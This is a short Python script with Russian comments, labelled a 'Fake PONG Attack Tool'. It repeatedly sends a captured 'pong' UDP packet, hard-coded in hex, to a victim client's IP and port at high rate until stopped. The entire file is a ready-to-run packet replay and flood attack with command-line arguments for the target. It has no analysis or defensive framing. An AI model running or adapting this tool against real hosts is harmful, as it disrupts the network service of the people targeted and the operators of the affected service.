import socket
import argparse
import time

def fake_pong_attack(victim_ip, victim_port, intensity):
    """
    Атака на клиента: отправка поддельных pong-пакетов.
    """
    # Данные перехваченного pong-пакета (Len=51)
    malicious_pong_packet = bytes.fromhex("46016e086e6dcb45252504230455804ec329265cd08b4fd2f633c764abbb43de783a36aacf421b632999f9c073e161d8594709")
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    packet_count = 0
    
    try:
        print(f"[+] Атака на клиента {victim_ip}:{victim_port} поддельными pong-пакетами")
        print("[+] Нажмите Ctrl+C для остановки")
        
        while True:
            sock.sendto(malicious_pong_packet, (victim_ip, victim_port))
            packet_count += 1
            if packet_count % 100 == 0:
                print(f"[+] Отправлено поддельных pong-пакетов: {packet_count}")
            time.sleep(intensity)
            
    except KeyboardInterrupt:
        print(f"\n[!] Атака остановлена. Всего отправлено пакетов: {packet_count}")
    finally:
        sock.close()

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Fake PONG Attack Tool")
    parser.add_argument("victim_ip", help="IP жертвы (клиент)")
    parser.add_argument("victim_port", type=int, help="Порт жертвы")
    parser.add_argument("--intensity", type=float, default=0.001, help="Интенсивность атаки")
    
    args = parser.parse_args()
    
    fake_pong_attack(args.victim_ip, args.victim_port, args.intensity)